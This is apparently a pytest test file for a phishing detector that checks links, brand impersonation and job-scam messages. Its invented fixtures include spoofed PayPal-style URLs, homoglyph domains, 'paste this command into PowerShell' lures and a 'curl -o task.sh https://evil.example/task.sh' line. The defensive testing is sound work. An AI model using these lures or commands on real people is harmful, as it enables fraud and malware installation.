"""
Links in a message, misleading links, claimed companies and job messages.
All messages are invented.  Nothing here needs the database or a model.
"""

import json
import re
import time
from datetime import date

import pytest

from backend.message_checks import run
from backend.message_checks.companies import COMPANIES_PATH, compare
from backend.message_checks.job_requests import WARNING, asks_to_run_something
from backend.message_checks.links import has_real_suffix, read_message, site_of
from backend.message_checks.user_pages import is_user_page
from backend.utils.helpers import extract_hostname
from config.product import PRODUCT_NAME


def each(score):
    """A scorer for many addresses from a function for one."""
    return lambda urls: [score(url) for url in urls]


def urls(text):
    return [link.url for link in read_message(text).links]


# --- Finding links -----------------------------------------------------------

@pytest.mark.parametrize("text, found", [
    ("Go to http://evil.example/verify and www.pay.example.",
     ["http://evil.example/verify", "www.pay.example"]),
    ("(see https://a.example/x), or \"https://b.example\"!", ["https://a.example/x", "https://b.example"]),
    ("https://a.example/page_(one)", ["https://a.example/page_(one)"]),
    ("**https://a.example/x**", ["https://a.example/x"]),
    ("Visit evil-shop.com/pay or evil.co.uk.", ["evil-shop.com/pay", "evil.co.uk"]),
    ("http://a.example,http://b.example/x,https://c.example",
     ["http://a.example", "http://b.example/x", "https://c.example"]),
    ("HTTPS://A.EXAMPLE/x", ["HTTPS://A.EXAMPLE/x"]),
    ("http://192.0.2.7/login and 192.0.2.8/login", ["http://192.0.2.7/login", "192.0.2.8/login"]),
    # Made harmless for sharing
    ("hxxps://evil[.]example/a", ["https://evil.example/a"]),
    ("hxxp[:]//evil[.]example and evil-shop [dot] com", ["http://evil.example", "evil-shop.com"]),
    ("hXXps[://]evil(.)example/x", ["https://evil.example/x"]),
    # Markup
    ('<a href="https://evil.example/x?a=1&amp;b=2">Open</a>', ["https://evil.example/x?a=1&b=2"]),
    ("<A HREF = https://evil.example/x>Open</A>", ["https://evil.example/x"]),
    ('<a href="//evil.example/x">a</a><a href="www.evil-shop.com">b</a>',
     ["https://evil.example/x", "www.evil-shop.com"]),
    ('<base href="https://evil.example/"><a href="login">a</a>', ["https://evil.example/login"]),
    ('<form action="https://evil.example/take"><input></form>', ["https://evil.example/take"]),
    ("[Open](https://evil.example/x) and <https://b.example/y>",
     ["https://evil.example/x", "https://b.example/y"]),
    # Attempts to hide a link from the reader of the markup
    ("<!-- https://evil.example/x -->", ["https://evil.example/x"]),
    ("<script> pay at https://evil.example/x", ["https://evil.example/x"]),
    ('<a href="https://a.example">see https://evil.example/x', ["https://a.example", "https://evil.example/x"]),
    ("<b https://evil.example/x>", ["https://evil.example/x"]),
    ('look <a href="https://evil.example/x', ["https://evil.example/x"]),
    ("<![odd https://evil.example/x", ["https://evil.example/x"]),
    ("https://ev\u200bil.example/x", ["https://evil.example/x"]),
    # Text without spaces around the address
    ("https://evil-shop.com\u3092\u958b\u304f", ["https://evil-shop.com"]),
    ("\u8a73\u7d30\u306fevil-shop.com\u3002", ["evil-shop.com"]),
])
def test_links_are_found(text, found):
    assert urls(text) == found


@pytest.mark.parametrize("text", [
    "no links here", "", "bob@corp.com, first.last@corp.com and a.b+tag@mail.corp.com",
    "Version 1.2.3 costs 1.50, e.g. today.It is late", "see report.zip, readme.md and notes.pdf",
    '<a href="mailto:bob@corp.com">Bob</a> <a href="tel:123">call</a> <a href="#top">up</a>',
    "https:// and http://", "192.168.0.0/24", '<img src="https://pictures.example/a.png">',
    '<html xmlns="http://www.w3.org/1999/xhtml"><!-- http://www.w3.org/TR --></html>',
])
def test_text_that_holds_no_link(text):
    assert urls(text) == []


@pytest.mark.parametrize("text, host, site", [
    ("https://paypal.com@evil.example/", "evil.example", "evil.example"),
    ("https://paypal.com:443@evil-shop.com/x", "evil-shop.com", "evil-shop.com"),
    ("paypal.com@evil-shop.com/login", "evil-shop.com", "evil-shop.com"),
    ("http://evil-shop.com\\@paypal.com", "evil-shop.com", "evil-shop.com"),
    ("https://p\u0430ypal.com/", "xn--pypal-4ve.com", "xn--pypal-4ve.com"),
    ("https://xn--pypal-4ve.com/", "xn--pypal-4ve.com", "xn--pypal-4ve.com"),
    ("https://paypal.com.evil.co.uk/x", "paypal.com.evil.co.uk", "evil.co.uk"),
    ("https://evil.github.io/x", "evil.github.io", "evil.github.io"),
    ("http://3221225991/", "192.0.2.7", "192.0.2.7"),
])
def test_real_site_of_a_link(text, host, site):
    [link] = read_message(text).links
    assert (link.host, link.site) == (host, site)


def test_repeated_links_count_once():
    text = ('http://a.example/ http://a.example <a href="http://a.example">http://a.example</a> '
            "evil-shop.com www.evil-shop.com https://evil-shop.com https://evil-shop.com/b")
    assert urls(text) == ["http://a.example", "www.evil-shop.com", "https://evil-shop.com",
                          "https://evil-shop.com/b"]


@pytest.mark.parametrize("wrapper", [
    "https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Fevil.example%2Fa&data=1",
    "https://www.google.com/url?q=https://evil.example/a&sa=D",
    "https://www.google.com/amp/s/evil.example/a",
    "https://l.facebook.com/l.php?u=https%3A%2F%2Fevil.example%2Fa",
    "https://urldefense.com/v3/__https://evil.example/a__;!!abc",
    "https://urldefense.proofpoint.com/v2/url?u=https-3A__evil.example_a&d=1",
])
def test_known_wrappers_are_looked_into(wrapper):
    assert urls(wrapper) == ["https://evil.example/a"]


def test_an_unknown_wrapper_is_not_trusted():
    address = "https://evil.example/?url=https://www.paypal.com/"
    assert urls(address) == [address]


HOSTILE = {
    "letters": "a", "angle": "<", "open tag": "<a ", "comment": "<!--", "bracket": "[",
    "markdown": "[a](", "dots": "a.", "domains": "a.co ", "schemes": "http://", "attribute": "<a href='",
    "long name": "https://" + "a." * 4_900 + "com/x ", "long hyphens": "https://" + "a-" * 4_900 + "b.com/x ",
    "long name behind an @": "https://paypal.com@" + "a." * 4_900 + "com/x ",
    "long name before an @": "https://paypal.com." + "a." * 4_900 + "\\@evil.example/x ",
    "longest names": "https://" + "a." * 124 + "com/x ",
    "commas": "http://a.com,", "entities": "&#", "section": "<![", "end tag": "</a", "hyphens": "a-",
    "process": "<?", "wide": "\u00e9.\u00e9 ", "defanged": "(.", "wide links": "http://\u00e9.com ",
    "links": "<a href=//a.com>", "script": "<script>", "at": "@a.com", "locals": "a.b+", "spaces": " ",
    "invisible": "\u200b", "nested": "(b)", "copied": "aaaa<http://a", "names": "paypal ",
    "claims": "your PayPal account verify ", "jobs": "interview download ", "verbs": "run the a ",
    "commands": "curl ", "pastes": "interview paste ", "shells": "interview terminal ",
    "user names": "https://paypal.com@a.co ", "requests": "please release the ", "alarms": "your account is locked ", "denied": "interview do not install ",
    "images": "<a href=//a.co><img alt=a>", "scripts": "<a onclick=a>", "many claims": "PayPal: https://a.co/ log in HSBC: ", "senders": "from: ", "lines": "\nPayPal a", "installs": "interview we install a ",
}


@pytest.mark.parametrize("piece", HOSTILE.values(), ids=HOSTILE.keys())
@pytest.mark.parametrize("start", ["", "interview [a](http://a.com/", "https://a.com/"])
def test_hostile_text_is_handled_quickly(piece, start):
    text = (start + piece * 10_000)[:10_000]
    began = time.perf_counter()
    run.check_contents(text, each(lambda url: 0.1))
    assert time.perf_counter() - began < 1.0       # takes under 0.1 s here


# --- Words of a link against its address ----------------------------------------

@pytest.mark.parametrize("text, warned", [
    ('<a href="https://evil.example/x">www.paypal.com</a>', True),
    ('<a href="https://evil.example/x"><b>https://www.paypal.com/login</b></a>', True),
    ('<a href="https://evil.example/x">Log in at paypal.com</a>', True),
    ("[paypal.com](https://evil.example/x)", True),
    ("www.paypal.com<https://evil.example/x>", True),
    ('<a href="https://paypal.com.evil.example/">paypal.com</a>', True),
    ('<a href="https://bit.ly/abc">www.paypal.com</a>', True),               # shorteners do count
    ('<a href="https://www.paypal.com/x">paypal.com</a>', False),
    ('<a href="https://www.google.de/x">google.com</a>', False),             # same owner
    ('<a href="https://evil.example/x">Open your file</a>', False),
    ('<a href="https://news.example/x">Node.js and ASP.NET news</a>', False),
    ('<a href="https://news.example/x">bob@corp.com</a>', False),
    ('<a href="https://shop.us1.list-manage.com/x">www.shop.com</a>', False),    # mail tracker
])
def test_words_that_name_another_site(text, warned):
    result = compare(read_message(text))
    assert bool(result.link_text) is warned


def test_mail_trackers_are_named_as_unknown():
    findings = run.check_contents(
        '<a href="https://shop.us1.list-manage.com/x">www.shop.com</a>', each(lambda url: 0.1))
    assert any("list-manage.com" in notice and "do not know where they end" in notice
               for notice in findings.notices)


@pytest.mark.parametrize("text", ["Pay at https://a.example/x", "Click here", "Pay (link) now"])
def test_plain_text_says_that_the_comparison_could_not_run(text):
    findings = run.check_contents(text, each(lambda url: 0.1))
    assert findings.checks["link_text"]["status"] == "not_run"
    assert findings.checks["link_text"]["verdict"] is None
    assert any("could not compare" in notice for notice in findings.notices)


# --- Claimed company -------------------------------------------------------------

@pytest.mark.parametrize("text, company", [
    ("PayPal: your account is limited. https://evil.example/x", "PayPal"),
    ("Your PayPal account was suspended. Verify it: https://evil.example/x", "PayPal"),
    ("This is HMRC. Claim your refund at https://hmrc-refund.example", "HMRC"),
    ("Claim it: https://evil.example/x\n\nKind regards,\nHSBC", "HSBC"),
    ("Open https://evil.example/x\n\nThe Microsoft account team", "Microsoft"),
    ("From: DHL Express <a@b.example>\nYour parcel waits: https://bit.ly/abc", "DHL"),
    ("Open https://evil.example/x\n\u00a9 2026 Netflix, Inc.", "Netflix"),
    ('<a href="https://evil.example/x">Sign in to Microsoft</a>', "Microsoft"),
    ("This is HMRC: https://gov.uk.evil.example/x", "HMRC"),
    ("GitHub security alert: https://github-login.github.io/x", "GitHub"),
    ("Your GTBank card is blocked, confirm it at https://gtb.evil.example", "GTBank"),
])
def test_claim_that_does_not_fit_the_link(text, company):
    [warning] = compare(read_message(text)).company
    assert company in warning


@pytest.mark.parametrize("text", [
    "I paid with PayPal yesterday. Photos: https://photos.example/x",
    "We compared Microsoft and Google clouds: https://news.example/x",
    "Your visa application was declined, see https://embassy.example/x",
    "Let us chase the invoice: https://corp.example/x",
    "PayPal: your account is limited. https://www.paypal.com/x",
    "PayPal: news. https://www.paypal.com/x and https://partner.example/y",     # nothing asked there
    "Amazon: confirm your order https://www.amazon.es/x",                        # unconfirmed domain
    "Paystack: your account is limited. https://paystack.com/x",
    "Your Amazon order failed, confirm it: https://www.amazon.com.br/x",
    "This is HMRC. https://www.gov.uk/x",
    "The Netflix Team\nhttps://www.facebook.com/x",
    "PayPal: your account is limited. Call us.",
    "Your PayPal account is ready. https://shop.example/x",                      # nothing pressing
])
def test_company_without_a_claim_or_with_its_own_link(text):
    assert not compare(read_message(text)).company


def test_company_list_is_well_formed():
    entries = json.loads(COMPANIES_PATH.read_text(encoding="utf-8"))["companies"]
    names = [name.lower() for entry in entries for name in (entry["name"], *entry.get("also", ()))]
    assert len(names) == len(set(names))
    today = date.today()
    confirmed, unconfirmed = set(), set()
    own_suffixes = {"gov.uk", "nhs.uk", "bnpparibas", "sbi", "cloud.microsoft"}
    kinds = set(json.loads(COMPANIES_PATH.read_text(encoding="utf-8"))["evidence"]) - {"unconfirmed"}
    for entry in entries:
        assert entry["domains"] or entry["unconfirmed"], entry["name"]
        confirmed |= set(entry["domains"])
        unconfirmed |= set(entry.get("unconfirmed", ()))
        for domain, evidence in entry["domains"].items():
            kind, checked = evidence.split()
            assert kind in kinds and date.fromisoformat(checked) <= today, domain
        for domain in [*entry["domains"], *entry.get("unconfirmed", ())]:
            assert domain == domain.lower() and re.fullmatch(r"[a-z0-9.-]+", domain)
            assert has_real_suffix(domain) or domain in own_suffixes, domain
            # An entry must not cover a place where anyone can put up a page
            assert site_of(domain) == site_of("x." + domain) or domain in own_suffixes, domain
    assert not confirmed & unconfirmed


@pytest.mark.parametrize("domain", [
    "gtbankplc.com", "ubanigeria.com", "amex.com", "santander.pl", "dpd.pl", "cb-w.com"])
def test_domains_of_others_or_nobody_are_not_in_the_list(domain):
    assert f'"{domain}"' not in COMPANIES_PATH.read_text(encoding="utf-8")


@pytest.mark.parametrize("text", [
    "GTBank: your account is limited. Verify it at https://www.gtbankplc.com/x",
    "American Express: your card is blocked. Verify it at https://amex.com/x",
    "Santander: your account is limited. Log in at https://santander.pl/x",
])
def test_a_removed_domain_causes_a_warning(text):
    assert compare(read_message(text)).company


# --- Pages that anyone can make --------------------------------------------------

@pytest.mark.parametrize("text, host", [
    ("Google: your account was suspended. Verify it at https://sites.google.com/view/x", "sites.google.com"),
    ("Google: verify your account https://docs.google.com/forms/d/e/x/viewform", "docs.google.com"),
    ("Microsoft: your password expires. Sign in https://acme.sharepoint.com/x", "acme.sharepoint.com"),
    ("Microsoft: unusual sign-in. Review it https://ms.eastus.cloudapp.azure.com/x", "ms.eastus.cloudapp.azure.com"),
    ("Microsoft: your invoice is overdue https://1drv.ms/x", "1drv.ms"),
    ("Telegram: your account is limited, confirm here https://t.me/verify_bot", "t.me"),
    ("WhatsApp: confirm your account https://wa.me/123", "wa.me"),
    ("Salesforce: confirm your account https://acme.force.com/x", "acme.force.com"),
    ("Facebook: your page will be locked. Appeal at https://www.facebook.com/case.77", "www.facebook.com"),
    ("PayPal: your account is limited. Pay https://paypal.me/someone", "paypal.me"),
    ("PayPal: your account is limited. Pay https://www.paypal.com/paypalme/someone", "www.paypal.com"),
    ("PayPal: your account is limited. https://paypal-help.github.io/x", "paypal-help.github.io"),
    ("PayPal: news https://sites.google.com/view/x", "sites.google.com"),     # another company's host
])
def test_a_page_that_anyone_can_make_is_no_proof(text, host):
    [warning] = compare(read_message(text)).company
    assert f"goes to {host}, where anyone can make a page" in warning


@pytest.mark.parametrize("url, expected", [
    ("https://www.google.com/x", False), ("https://accounts.google.com/x", False),
    ("https://drive.google.com/x", True), ("https://www.facebook.com/help/1", False),
    ("https://m.facebook.com/someone", True), ("https://www.facebook.com/", False),
    ("https://github.com/login", False), ("https://github.com/acme/tool", True),
    ("https://slack.com/x", False), ("https://acme.slack.com/x", True),
    ("https://www.paypal.com/activity", False), ("https:\\\\github.com\\acme\\tool", True),
    ("https://customervoice.microsoft.com/x", True), ("https://lookerstudio.google.com/x", True),
    ("https://www.google.com/maps/d/viewer?mid=x", True), ("https://www.google.com/maps/dir/x", False),
    ("https://storage.cloud.google.com/x", True), ("https://acme.my.salesforce.com/x", True),
    ("https://www.ebay.com/usr/someone", True), ("https://www.ebay.com/help", False),
    ("https://192.0.2.1/x", False), ("https://notsharepoint.com/x", False),
])
def test_user_pages(url, expected):
    assert is_user_page(url, extract_hostname(url)) is expected


# --- Several links and several companies -------------------------------------------

EVIL = "https://evil.example/login"


@pytest.mark.parametrize("text", [
    f"PayPal: your account is limited. Verify {EVIL} or see https://www.paypal.com/help",
    f"PayPal: your account is limited. See https://www.paypal.com/help or verify at {EVIL}",
    f"PayPal: your account is limited. Verify at {EVIL}\n\n\u00a9 2026 Google LLC https://www.google.com/about",
    # Nothing is asked beside the link, but only Google has a link of its own
    "From: PayPal\nHello. More at https://evil.example/x\n\n\u00a9 2026 Google LLC https://www.google.com/about",
    f"PayPal: your account is limited.\n{EVIL}\nHelp: https://www.paypal.com/help",
    "PayPal: please verify your account. Click here: https://evil.example/x\nhttps://www.paypal.com/help",
    'PayPal: hello. <a href="https://evil.example/x">Restore access</a> <a href="https://www.paypal.com">Help</a>',
])
def test_a_genuine_link_does_not_silence_the_rule(text):
    [warning] = [text for text in compare(read_message(text)).company if "PayPal" in text]
    assert "evil.example" in warning


GENUINE = "\nHelp: https://www.paypal.com/help"
TROUBLE = "PayPal: your account is suspended. Verify it now."
BUTTONS = '<br><a href="https://evil.example/x"><img src="b.png"{}></a><br><a href="https://www.paypal.com">Home</a>'


@pytest.mark.parametrize("text", [
    TROUBLE + BUTTONS.format(""),
    TROUBLE + BUTTONS.format(' alt="Verify"'),
    TROUBLE + '<form action="https://evil.example/x"><input name="pin"></form><a href="https://www.paypal.com">Home</a>',
    TROUBLE + " https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Fevil.example%2Fa&data=1" + GENUINE,
    TROUBLE + " Here is what happened, in full detail, on this page: https://evil.example/x" + GENUINE,
    "PayPal: https://evil.example/x - do this today or lose access to your money." + GENUINE,
    "PayPal: your account is suspended. Contact our agent: https://evil.example/x" + GENUINE,
    "PayPal: hello Sam. Our agent https://evil.example/x waits, or you will lose everything." + GENUINE,
    'PayPal: View our terms at https://www.paypal.com/terms.\nYour account is locked, verify it: '
    '<a href="https://evil.example/x">View</a>',
])
def test_a_link_cannot_hide_beside_a_genuine_one(text):
    [warning] = compare(read_message(text)).company
    assert "evil.example" in warning


@pytest.mark.parametrize("request_text", [
    "View your statement", "Download your invoice", "Accept the money", "Settle the balance",
    "Release the funds", "Submit your ID", "Cancel the payment", "Activate your card", "Open your case",
])
@pytest.mark.parametrize("start", ["PayPal: your account is suspended. ", "PayPal: hello Sam. "])
def test_a_request_about_something_of_value(start, request_text):
    assert compare(read_message(f"{start}{request_text}: https://evil.example/x{GENUINE}")).company


@pytest.mark.parametrize("text", [
    "HSBC: how to spot fraud. Never share your password. Learn about suspicious messages at "
    "https://www.hsbc.co.uk/fraud and https://www.actionfraud.police.uk",
    "Barclays: if your card is locked, call us. Report suspicious calls at "
    "https://www.actionfraud.police.uk or see https://www.barclays.co.uk/fraud",
    "Zoom: you are invited to a meeting. Join https://zoom.us/j/1 . Confirm your time zone at "
    "https://www.time.example",
    "Our river charity: pay by card or via your PayPal account at https://river.example/give and "
    "confirm your gift.",
    TROUBLE + ' <a href="https://www.paypal.com/x">Verify</a><a href="https://www.facebook.com/paypal"><img src="f.png"></a>',
])
def test_ordinary_messages_that_were_flagged(text):
    assert not compare(read_message(text)).company


@pytest.mark.parametrize("text", [
    "PayPal: your account is limited. Verify https://x.gov.uk.evil.example/a",
    "PayPal: your account is limited. Verify https://town.gov.br/login",      # a site that was broken into
    "PayPal: your account is limited. Sign in with your PayPal account at https://evil.example/x",
])
def test_the_exceptions_do_not_open_a_way_round(text):
    assert compare(read_message(text)).company


@pytest.mark.parametrize("genuine", ["", " See also https://www.paypal.com/help"])
@pytest.mark.parametrize("link", [
    "https://city.gov.br/wp/pp.html", "https://city.gov.br/out?u=https://evil.example/m",
    '<a href="https://city.gov.br/x">PayPal</a>', "https://paypal-help.go.it/x",
])
def test_a_hacked_public_site_is_no_way_round(link, genuine):
    assert compare(read_message(f"PayPal: your account is suspended. Fix this now: {link}{genuine}")).company


def test_a_public_site_without_a_genuine_link_is_foreign():
    assert compare(read_message("PayPal: hello https://city.gov.br/x")).company


@pytest.mark.parametrize("label", ["Resolution Centre", "Customer Care Team", "PayPal Support"])
def test_a_help_desk_is_not_somebody_elses_name(label):
    assert compare(read_message(
        "PayPal: your account is suspended.\nWe care about your privacy and wrote this for you.\n"
        f"{label} https://evil.example/x\nhttps://www.paypal.com/help")).company


@pytest.mark.parametrize("path", [
    "us/invoice/p", "%69nvoice/p", "en-gb/invoice/p", "x/../invoice/p", "/invoice/p"])
def test_other_spellings_of_the_paypal_invoice_page(path):
    [text] = compare(read_message(f"PayPal: Pay the invoice https://www.paypal.com/{path}")).company
    assert "Anyone can write" in text


@pytest.mark.parametrize("pay", ["Pay the invoice", "Hello"])
def test_paypal_invoice_page_is_a_request_that_anyone_can_write(pay):
    result = compare(read_message(f"PayPal: {pay} https://www.paypal.com/invoice/p/#ABC"))
    [text] = result.company or result.company_notes
    assert re.search("[Aa]nyone can write", text) and "make a page" not in text
    assert bool(result.company) is (pay != "Hello")


GENUINE_MAIL = [
    "From: Netflix\nNew this week: https://www.netflix.com/title/1\nRead the interview: "
    "https://magazine.example/story\nFollow us: https://www.instagram.com/netflix "
    "https://www.facebook.com/netflix\nUnsubscribe: https://www.netflix.com/unsubscribe",
    "From: PayPal\nYou sent 12.00 EUR to Corner Books. Paid with your Visa card.\n"
    "See the payment: https://www.paypal.com/activity/1\nCorner Books: https://cornerbooks.example\n"
    "Help: https://www.paypal.com/help",
    "From: PayPal\nYour Visa card payment was declined by the bank.\nSee https://www.paypal.com/activity/1\n"
    "Shop: https://cornerbooks.example",
    "From: Amazon\nYour Amazon order has been sent. Track it: https://www.amazon.com/track/1\n"
    "Get the app: https://apps.apple.com/app/x https://play.google.com/store/apps/x",
    "From: GitHub\nYour pull request was merged: https://github.com/acme/tool/pull/3\n"
    "Settings: https://github.com/settings/notifications",
    "From: Google\nAna shared a document with you: https://docs.google.com/document/d/1",
    "From: LinkedIn\nAna sent you a message: https://www.linkedin.com/comm/messaging/1\n"
    "Her profile: https://www.linkedin.com/in/ana",
    "From: Spotify\nYour year in music: https://spotify.us1.list-manage.com/track/click?u=1",
]


@pytest.mark.parametrize("text", GENUINE_MAIL)
def test_genuine_newsletters_and_receipts_cause_no_warning(text):
    assert compare(read_message(text)).company == []


@pytest.mark.parametrize("text", [*GENUINE_MAIL, "PayPal: hello https://www.paypal.com/x",
                                  "Amazon: hello https://www.amazon.es/x"])
def test_no_reason_calms_the_reader(text):
    [*reasons] = run.check_contents(text, each(lambda url: 0.1)).checks["claimed_company"]["reasons"]
    assert reasons
    for reason in reasons:
        assert not re.search(r"\bfit|belong|genuine|safe|trust", reason), reason


def test_foreign_links_are_named_without_a_warning():
    [note] = compare(read_message(GENUINE_MAIL[1])).company_notes
    assert "PayPal" in note and "cornerbooks.example" in note


# --- Addresses that pretend --------------------------------------------------------

@pytest.mark.parametrize("text, warned", [
    ("See https://paypal.com@evil.example/login", True),
    ("See https://www.paypal.com:pay@evil.example/login", True),
    ("See https://paypal.com%2Flogin@evil.example/x", True),
    ('<a href="https://paypal.com@evil.example/login">Open</a>', True),
    ("See https://ana@files.example/x", False),
    ("See https://paypal.com@www.paypal.com/x", False),
    ("Write to ana@paypal.com", False),
])
def test_name_before_the_at_sign(text, warned):
    findings = run.check_contents(text, each(lambda url: 0.1))
    found = [warning["text"] for warning in findings.warnings if warning["code"] == "LINK_TEXT_MISMATCH"]
    assert bool(found) is warned
    if warned:
        assert "paypal.com" in found[0] and "evil.example" in found[0]


def test_ftp_and_drawn_links_are_found():
    assert [link.host for link in read_message("Get ftp://files.example/a.zip").links] == ["files.example"]
    drawn = '<svg><a xlink:href="https://evil.example/x"><text>www.paypal.com</text></a></svg>'
    message = read_message(drawn)
    assert [link.url for link in message.links] == ["https://evil.example/x"]
    assert compare(message).link_text


def test_drawn_link_that_shows_a_bare_name():
    drawn = '<svg><g><a xlink:href="https://evil.example/x"><text x="1"><tspan>paypal.com</tspan></text></a></g></svg>'
    [warning] = compare(read_message(drawn)).link_text
    assert "paypal.com" in warning and "evil.example" in warning


@pytest.mark.parametrize("markup, unread", [
    ('<a href="javascript:go(1)">Open</a>', True), ('<button onclick="go()">Pay</button>', True),
    ('<form action="javascript:go()"><input></form>', True), ('<a href="#" onclick="go()">Open</a>', True),
    ('<a href="https://a.example" onclick="count()">Open</a>', False),
    ("""<button onclick="location.href='https://evil.example/x'">Pay</button>""", False),
    ('<a href="https://a.example">Open</a>', False),
])
def test_a_target_that_only_a_script_knows(markup, unread):
    findings = run.check_contents(markup, each(lambda url: 0.1))
    assert any("target could not be read" in notice for notice in findings.notices) is unread
    if "evil" in markup:
        assert [link["site"] for link in findings.links["links"]] == ["evil.example"]


# --- Job messages ----------------------------------------------------------------

@pytest.mark.parametrize("text", [
    "We loved your CV. For the coding test, git clone the repo and run npm install.",
    "Next step of the interview: please download our meeting app and join.",
    "Your coding challenge is here: https://github.com/acme-example/test-task",
    "Before the onboarding interview you will need to install AnyDesk.",
    "Position: React developer. Please run the project locally and send a video.",
    "Interview task attached: assessment.zip, password 1234",
    "Job offer attached. Please enable macros to read it.",
    "Hi, recruiter here. Test task: https://files.example/task.dmg",
    "Skills test for the vacancy: download the project, unzip it and start the server.",
    "Interview: to fix your camera, copy this line and paste it into Terminal.",
    "Interview: open PowerShell and paste the command below.",
    "Interview: press Windows + R, then paste the text and press Enter.",
    "Recruiter here. Press Win+R to start the video check.",
    "For the interview task: curl -o task.sh https://evil.example/task.sh",
    "For the interview task: wget https://evil.example/task.sh",
    "Recruiter here. Can you get it working locally? https://github.com/acme-example/app",
    "Before the interview, install our meeting client.",
    "Before the interview, please install Python.",
    "Job offer: do not forget to download the application.",
    "Job offer: download the application and fill in the form.",
    "No worries about the interview. Coding test: https://github.com/acme-example/app",
])
def test_job_message_that_asks_to_run_something(text):
    assert asks_to_run_something(read_message(text))


@pytest.mark.parametrize("text", [
    "Hi, I am a recruiter at Acme. We have a role for a backend engineer. Are you free on Tuesday? "
    "The job description is attached as a PDF.",
    "You will build applications and run projects for our clients. The interview is on Zoom.",
    "We are hiring. You will maintain open source projects and install software for clients.",
    "Recruiter here. Our open source work is at https://github.com/acme-example/tool",
    "Please open the attached job description (PDF) before the interview.",
    "The interview is on Teams. Open the calendar invite to join.",
    "Experience with TeamViewer is a plus for this role and position.",
    "Hello, thank you for your application. We would like to invite you to an interview next week.",
    "IT: please install the Office update before Friday.",                   # no job
    "Please download the project files and run the installer.",              # no job
    "The release candidate is ready, install it today.",
    "We are hiring an electrician. You need to install the wiring for the project.",
    "Vacancy: kitchen fitter. Must install the units and the worktops with our teams.",
    "Interview for an airport job: we meet at Terminal 2, open the terminal 2 map.",
    "Recruiter here. The role needs experience with PowerShell and curl.",
    "Our technical interview is a chat, no coding test. Our work: https://github.com/acme-example/app",
    "Recruitment update: please download the attached application form (PDF).",
    "The interview is by phone. You do not need to install any software.",
    "Recruiter here. We work locally in Lagos: https://acme.example/jobs",
])
def test_ordinary_message_is_not_a_run_request(text):
    assert not asks_to_run_something(read_message(text))


@pytest.mark.parametrize("text, asks", [
    ("Without delay download the project", True),
    ("Please download the application form (zip) and open it", True),
    ("Download the app guide and run it", True),
    ("Download the client pack and start it", True),
    ("Open the PDF viewer app and install the update", True),
    ("Please download the application form (PDF)", False),
    ("Download the application form and start your application", False),
    ("You can apply without a download of our app", False),
    ("Download the application form and fill in your zip code", False),
])
def test_documents_and_denials_in_job_messages(text, asks):
    assert asks_to_run_something(read_message(f"Interview for a developer role. {text}.")) is asks


def test_run_warning_says_that_nothing_was_scanned():
    assert f"{PRODUCT_NAME} does not scan the code or files" in WARNING
    findings = run.check_contents("Coding test: git clone the repo", None)
    assert findings.warnings == [{"code": "RUN_REQUEST", "text": WARNING}]
    assert findings.raised_by == ["run_request"]


# --- Limit and results -------------------------------------------------------------

def many_links(count):
    return " ".join(f"https://site{number}.example/x" for number in range(count))


def test_links_above_the_limit_are_counted_and_named():
    asked = []
    findings = run.check_contents(many_links(305), lambda urls: asked.append(urls) or [0.1] * len(urls))
    assert [len(urls) for urls in asked] == [run.MAX_LINKS_CHECKED] == [300]       # one batch
    assert (findings.links["found"], findings.links["checked"], findings.links["not_checked"]) == (305, 300, 5)
    assert any(notice.startswith("5 of the 305 links") for notice in findings.notices)
    assert findings.raised_by == ["unchecked_links"]


def test_exactly_the_limit_leaves_nothing_out():
    findings = run.check_contents(many_links(300), each(lambda url: 0.1))
    assert findings.links["not_checked"] == 0 and findings.raised_by == []
    assert not any("were not checked" in notice for notice in findings.notices)


def test_one_link_that_fails_is_not_passed_over():
    findings = run.check_contents(
        "https://a.example https://b.example", each(lambda url: None if "b." in url else 0.1))
    assert findings.links["not_checked"] == 1 and findings.raised_by == ["unchecked_links"]
    assert "1 of the 2 links in the message were not checked." in findings.notices


def test_many_links_to_one_site_do_not_push_another_site_out():
    text = " ".join(f"https://news.example/{n}" for n in range(400)) + " https://evil.example/x"
    findings = run.check_contents(text, each(lambda url: 0.95 if "evil" in url else 0.05))
    assert findings.links_score == 0.95


def test_misleading_link_is_always_among_the_checked_ones():
    text = many_links(400) + ' <a href="https://evil.example/x">www.paypal.com</a>'
    findings = run.check_contents(text, each(lambda url: 0.95 if "evil" in url else 0.05))
    assert findings.links_score == 0.95 and "link_text" in findings.raised_by


def test_a_site_name_that_cannot_exist_is_not_scored():
    longest = "a." * 125 + "com"                    # 253 characters
    asked = []
    text = f"https://{longest}/x https://b{longest}/x https://paypal.com@{'a.' * 4_000}com/x"
    findings = run.check_contents(text, lambda urls: asked.extend(urls) or [0.1] * len(urls), True)
    assert asked == [f"https://{longest}/x"]
    assert findings.links["checked"] == 1 and findings.links["not_checked"] == 2
    assert "unchecked_links" in findings.raised_by                 # at least MEDIUM_RISK
    assert ["too long to be real" in link["reasons"][0] for link in findings.links["links"]].count(True) == 2


@pytest.mark.parametrize("name, score", [("paypal.com." + "a." * 200 + "x1", 0.85), ("a-" * 200 + "b", 0.55)])
def test_a_long_name_does_not_hide_the_site_behind_an_at(name, score):
    """Browsers refuse the long name, but other programs go to evil.example."""
    link = f"https://{name}\\@evil.example/login"
    findings = run.check_contents(f"Please open {link} now", each(lambda url: 0.1), True)
    assert findings.links_score == score and findings.links["not_checked"] == 0
    assert "evil.example" in findings.links["links"][0]["reasons"][0]
    without = run.check_contents(f"Please open {link} now", each(lambda url: 0.1), False)
    assert without.links["not_checked"] == 1 and "unchecked_links" in without.raised_by


def test_links_without_a_result_never_look_checked():
    for score_link, status in ((None, "not_run"), (each(lambda url: None), "failed")):
        findings = run.check_contents("https://a.example https://b.example", score_link)
        assert findings.links_score is None
        assert findings.checks["message_links"]["status"] == status
        assert findings.checks["message_links"]["verdict"] is None
        assert findings.links["checked"] == 0 and findings.links["not_checked"] == 2
        assert any("None of the 2 links" in notice for notice in findings.notices)


def test_rules_never_say_low_risk():
    findings = run.check_contents('Hello <a href="https://a.example">there</a>', each(lambda url: 0.1))
    for name in ("link_text", "claimed_company", "run_request"):
        assert findings.checks[name]["verdict"] is None
        assert findings.checks[name]["reasons"]


def test_other_languages_are_named():
    findings = run.check_contents(
        "Veuillez confirmer votre compte bancaire imm\u00e9diatement s'il vous pla\u00eet", None)
    assert any("English" in notice for notice in findings.notices)
